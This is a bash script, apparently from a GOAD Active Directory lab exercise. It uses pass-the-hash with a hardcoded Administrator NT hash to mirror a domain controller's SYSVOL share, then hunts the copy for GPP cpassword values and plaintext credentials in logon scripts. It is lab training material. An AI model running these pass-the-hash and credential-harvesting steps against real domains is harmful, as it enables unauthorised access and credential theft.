#!/usr/bin/env bash
# SYSVOL scan: walk \\winterfell\SYSVOL recursively, hunt classic GOAD/AD
# treasures: GPP cpassword in Groups.xml, plaintext creds in logon scripts,
# certutil/wevtutil bytes, etc.

LOOT=/home/kali/Desktop/GOAD-DOC/4.6_domain-fun/_loot
mkdir -p "$LOOT/sysvol"

echo "[*] Mirror SYSVOL via smbclient (Administrator PtH)"
smbclient //winterfell.north.sevenkingdoms.local/SYSVOL \
  -U "Administrator%dbd13e1c4e338284ac4e9874f7de6ef4" \
  --pw-nt-hash \
  -c "recurse ON; prompt OFF; lcd $LOOT/sysvol; mget *" \
  2>&1 | tail -5
echo
echo "[*] Files recovered:"
find "$LOOT/sysvol" -type f 2>/dev/null | wc -l
echo
echo "[*] Hunt for GPP cpassword / hardcoded credentials:"
grep -rEl "cpassword|Password" "$LOOT/sysvol" 2>/dev/null | head -10
echo
echo "[*] Look at any .xml under Preferences/Groups/ (GPP Group Policy Preferences — classic):"
find "$LOOT/sysvol" -type f -iname "Groups.xml" 2>/dev/null
echo
echo "[*] Look at startup/logon scripts:"
find "$LOOT/sysvol" -type f \( -iname "*.bat" -o -iname "*.ps1" -o -iname "*.vbs" \) 2>/dev/null | head -10
